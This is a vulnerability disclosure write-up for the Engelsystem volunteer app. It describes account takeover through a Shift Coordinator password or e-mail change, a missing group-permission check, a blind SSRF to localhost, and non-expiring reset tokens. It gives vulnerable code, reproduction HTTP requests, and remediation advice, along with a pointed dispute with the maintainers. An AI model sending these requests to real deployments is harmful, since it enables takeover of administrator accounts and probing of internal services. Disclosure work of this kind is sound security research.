# Engelsystem — Multiple Authorization, Account Takeover, and SSRF Vulnerabilities

**Author:** tralsesec
**Affected:** `engelsystem/engelsystem` (branch `39c3`, reproduced on `main` as of 2026-09-23)
**Disclosure window:** 90 days (expired 2026-12-23)
**Status:** Partially patched without advisory / **CVE assignment refused by project CNA**

---

## Summary

Five security issues were reported via coordinated disclosure on September 23, 2026. The two most severe issues allow any user holding the **Shift Coordinator** permission (ID `60`) to take over higher-privileged accounts, including administrators. An independent **blind SSRF** grants server-side HTTP requests with loopback reachability.

The maintainers declined to publish a security advisory, declined to request CVE IDs via their GitHub CNA, and framed enforcing privilege boundaries in code as a *"feature request"* because they personally know their volunteers. The report is published here after the expiration of the 90-day embargo for public documentation and MITRE CVE review.

| # | Vulnerability | Component | Status | Vendor Classification |
|---|---|---|---|---|
| 1 | Arbitrary password change across privilege boundaries | `admin_user.php` (`action=change_pw`) | Fixed silently in [`55e497a`](https://github.com/engelsystem/engelsystem/commit/55e497a73f32b0223b478332798723a731ca83b3) | "Bug / enforcing social rules" |
| 2 | Unauthorized e-mail change across privilege boundaries | `admin_user.php` (`action=save`, `email_human`) | Fixed in [`55e497a`](https://github.com/engelsystem/engelsystem/commit/55e497a73f32b0223b478332798723a731ca83b3) | "See 1." |
| 3 | Missing `admin_groups` check for group modifications on other users | `admin_user.php` (`action=save_groups`) | Open | "Works as intended" |
| 4 | Blind SSRF with loopback reachability (`GuzzleHttp/7`) | `/admin/schedule/edit` | Open | "Problem for the network layer" |
| 5 | Missing time-based expiration check for password-reset tokens | `PasswordResetController::requireToken()` | Fixed on 2026-09-29 | Claimed "already fixed before being reported" *(contradicted by 2026-09-30 mail)* |

*(Additional code-quality observations — Carbon float casting in `subHours(.5)`, raw token storage at rest, hardcoded TTL — were submitted on 2026-09-30 as non-CVE hardening notes.)*

---

## Disclosure Timeline

* **2026-09-23** — Full report with sanitized PoCs sent to `contact@engelsystem.de` (`90-day embargo` ending `2026-12-23`). The email landed in the maintainers' spam folder unnoticed.
* **2026-09-30** — Opened public issue [`#1714`](https://github.com/engelsystem/engelsystem/issues/1714) to flag the unanswered email. Maintainer `msquare` retrieved the mail from spam, closed the issue, thanked for the *"precise description"*, and confirmed that **Issue #5** had been patched *"yesterday"* (2026-09-29 — six days *after* the report). Confirmed the fix and sent three additional hardening notes the same evening.
* **2026-11-07** — Follow-up sent asking for status updates. No reply.
* **2026-12-02** — Embargo reminder sent: 90 days expire on `2026-12-23`, after which findings would be published and submitted to MITRE if no CVEs existed.
* **2026-12-06+** — Maintainer `Igel` responded on behalf of the project:
  * Classified cross-privilege password and e-mail changes (#1, #2) as *"enforcing social rules by means of software"* / a *"feature request"*, relying on audit logs and personal trust in volunteers, despite quietly fixing them in commit `55e497a73f32b0223b478332798723a731ca83b3`.
  * Dismissed #4 (blind SSRF against `localhost`) as a *"network layer"* problem.
  * Contradicted `msquare`'s September 30 email by claiming #5 was *"already fixed before being reported"*.
  * Stated no dedicated security release was needed and refused to request CVE IDs via GitHub CNA.
  * Appended a newly added repository footer warning that Engelsystem *"does not accept LLM generated reports"* (referencing a `CONTRIBUTING.md#llm-usage` clause threatening bans on mere suspicion).
* **2026-12-23** — 90-day coordinated disclosure embargo expired.
* **2026-12-26** — Public disclosure published; CVE requests submitted to MITRE.

---

## Maintainer Posture & Downstream Risk

Engelsystem runs volunteer logistics across the CCC ecosystem and hundreds of external events. Calling broken authorization a *"social rule"* because *"we know our volunteers in person"* ignores everyone running it outside their living room.

The report sat in spam for a week, follow-ups went unanswered for a month, and a post-report patch was described as pre-existing. The reply closed with an anti-LLM disclaimer *threatening bans for discussing it.* They spent more words policing formatting than explaining why a Shift Coordinator could reset admin passwords. Cute posture for a decade-old PHP volunteer app.

---

## Technical Details & Proof of Concept

All tests were performed exclusively in an authorized local test environment using test accounts. Session cookies, CSRF tokens, passwords, and personal data are replaced with placeholders. The issues were reproduced on branch `39c3` and on the `main` branch as of September 23, 2026.

The most severe impact is a complete takeover of a higher-privileged account by a user who only holds the **Shift Coordinator** permission (permission ID `60`).

---

### 1. Arbitrary Password Change of Higher-Privileged Accounts

**Affected component:** `engelsystem/includes/pages/admin_user.php`, function `admin_user()`, `action=change_pw`
**Status:** Fixed in [`55e497a73f32b0223b478332798723a731ca83b3`](https://github.com/engelsystem/engelsystem/commit/55e497a73f32b0223b478332798723a731ca83b3)

The password-change handler accepts a user-controlled target ID without performing a privilege-hierarchy check, requiring a dedicated password-management permission, or enforcing the default minimum password length (8 characters):

```php
case 'change_pw':
    if (
        $request->postData('new_pw') != ''
        && $request->postData('new_pw') == $request->postData('new_pw2')
    ) {
        $user_source = User::find($user_id);
        auth()->setPassword($user_source, $request->postData('new_pw'));
        engelsystem_log(
            'Set new password for ' . User_Nick_render($user_source, true)
        );
        $html .= success(__('Password reset done.'), true);
    }
```

In the tested configuration, the only permission required to reach this function was **Shift Coordinator** (ID `60`).

#### Reproduction

```http
POST /admin-user?action=change_pw&id=1 HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED>

_token=<CSRF_TOKEN>&new_pw=<TEST_PASSWORD>&new_pw2=<TEST_PASSWORD>
```

* **Target:** User ID `1` (administrator / higher-privileged account)
* **Observed result:** The request was accepted, the password of user ID `1` was changed, and login with the new test password succeeded.
* **Security impact:** Direct takeover of higher-privileged accounts by a Shift Coordinator.

#### Recommended Remediation

* Require a dedicated permission (e.g., `user.password.edit`) for changing another user's password.
* Do not bundle `admin_user` into the Shift Coordinator role without granular sub-permissions.
* Enforce a server-side privilege hierarchy blocking lower-privileged users from modifying credentials of higher-privileged accounts.
* Enforce minimum password policy, consider re-authentication for privileged changes, and invalidate existing sessions after a password reset.

---

### 2. Unauthorized Modification of Another User's E-Mail Address

**Affected component:** `engelsystem/includes/pages/admin_user.php`, function `admin_user()`, `action=save`

**Status:** Fixed in [`55e497a73f32b0223b478332798723a731ca83b3`](https://github.com/engelsystem/engelsystem/commit/55e497a73f32b0223b478332798723a731ca83b3)

The handler selects the target account using `id` and overwrites the e-mail address whenever the target user has enabled the `email_human` communication preference (*"Allow Heaven Angels to contact me by e-mail"* in `/settings/profile`):

```php
$user_source = User::findOrFail($user_id);

$email = $request->postData('mail');

if (
    $user_source->email !== $email
    && User::whereEmail($email)
        ->whereNot('id', $user_source->id)
        ->exists()
) {
    $html .= error(
        __('settings.profile.email.already-taken') . "\n",
        true
    );
    break;
}

if ($user_source->settings->email_human) {
    $changed_email = $user_source->email !== $email;
    $user_source->email = $email;
}

$user_source->save();
```

`email_human` is a communication preference, not an authorization control.

#### Reproduction

```http
POST /admin-user?action=save&id=1 HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED>

_token=<CSRF_TOKEN>&mail=<ATTACKER_CONTROLLED_TEST_ADDRESS>&active=1&goodie=1
```

* **Precondition:** Target user has `email_human` enabled.
* **Observed result:** The e-mail address of user ID `1` was changed to the attacker-controlled test address, persisted by `$user_source->save()`, and recorded in the update log.
* **Security impact:** Chained with the password-reset workflow, changing a higher-privileged account's e-mail enables complete account takeover.

#### Recommended Remediation

* Introduce a dedicated permission (e.g., `user.email.edit`) and enforce privilege hierarchy checks.
* Stop using `email_human` as an authorization gate.
* Require confirmation for privileged e-mail changes, notify the previous address, and invalidate existing reset tokens on change.

---

### 3. Missing Authorization Check in Group Management

**Affected component:** `engelsystem/includes/pages/admin_user.php`, function `admin_user()`, `action=save_groups`

**Status:** Open (vendor states *"works as intended"*)

When modifying another user's groups, `$angel->id != $user->id` evaluates to `true`, bypassing the `admin_groups` permission check. The handler only checks the group hierarchy afterward:

```php
if (
    $my_highest_group
    && (
        empty($angel_highest_group)
        || ($my_highest_group->id >= $angel_highest_group->id)
    )
) {
    $groups_source = changeableGroups($my_highest_group->id, $angel->id);
    ...
}
```

#### Reproduction

```http
POST /admin-user?action=save_groups&id=<TARGET_USER_ID> HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED>

_token=<CSRF_TOKEN>&groups%5B%5D=<GROUP_ID>
```

* **Observed result:** A Shift Coordinator without `admin_groups` modified another user's group memberships across available groups (`Angel`, `API`, `Goodie Manager`, `Guest`, `Shift Coordinator`, `Voucher Angel`, `Welcome Angel`), as long as the target did not sit above the caller in the group hierarchy.
* **Security impact:** Unauthorized role propagation — a Shift Coordinator can distribute their own role or lower-level groups to additional accounts without possessing `admin_groups`.

#### Recommended Remediation

* Require `admin_groups` for every group modification, including changes to other users, before processing the target ID.
* Enforce both permission checks and privilege hierarchy checks.

---

### 4. Blind SSRF Through Schedule Management

**Affected component:** `/admin/schedule/edit`

**Status:** Open (vendor states *"problem for the network layer"*)

The schedule-management endpoint accepts a user-controlled URL and fetches it server-side using `GuzzleHttp/7` with loopback reachability.

#### Reproduction

Start a listener on the application host:

```text
nc -lnvp 1337
```

Submit a schedule pointing to `localhost`:

```http
POST /admin/schedule/edit HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: session=<REDACTED>

_token=<CSRF_TOKEN>&name=ssrf-test&url=http%3A%2F%2Flocalhost%3A1337%2Fssrf&shift_type=1&search_terms=&minutes_before=15&minutes_after=15
```

Observed callback on the listener:

```text
connect to [::1]:1337 from [::1]:48920 ([::1]:48920)
GET /ssrf HTTP/1.1
Host: localhost:1337
User-Agent: GuzzleHttp/7
```

* **Confirmed evidence:** User-controlled URL input, server-side HTTP request via Guzzle, and successful reachability to the loopback interface (`[::1]`).

#### Recommended Remediation

* Enforce an allowlist of permitted schedule sources.
* Reject loopback, link-local, private, and reserved IP ranges after DNS resolution and across redirects.
* Restrict redirects, set strict connection timeouts, and apply egress network restrictions.

---

### 5. Missing Time-Based Expiration for Password-Reset Tokens

**Affected component:** `PasswordResetController::requireToken()`

**Status:** Fixed on 2026-09-29 (confirmed 2026-09-30)

At the time of the report, token lookup checked only whether a matching database row existed, without comparing `created_at` against an expiration window or checking an `expires_at` column:

```php
$token = $request->getAttribute('token');
$reset = PasswordReset::whereToken($token)->first();

if (!$reset) {
    throw new HttpNotFound();
}
```

The corresponding model maintained `created_at` via Eloquent timestamps without enforcing TTL expiration:

```php
/**
 * @property string      $token
 * @property Carbon|null $created_at
 */
class PasswordReset extends HasUserModel
{
    public $timestamps = true;

    public const UPDATED_AT = null;

    protected $fillable = [
        'user_id',
        'token',
    ];
}
```

#### Recommended Remediation

* Enforce a defined server-side TTL based on `created_at` (or an explicit `expires_at` column).
* Invalidate tokens after successful use and invalidate prior reset tokens when a new reset is requested.

#### Post-Fix Hardening Observations (2026-09-30, Non-CVE)

* **Carbon type safety:** `Carbon::now()->subHours(.5)` passes a float to `subHours()`; prefer `subMinutes(30)` to avoid float-casting issues and deprecation warnings in strict-typing environments.
* **Token hashing at rest:** `postReset()` stores the raw token in `PasswordReset::token`; hash it with SHA-256 (`hash('sha256', $token)`) before persistence and compare against the hash in `requireToken()`.
* **Configurable TTL:** Move the hardcoded 30-minute expiration window to `config/app.php`.
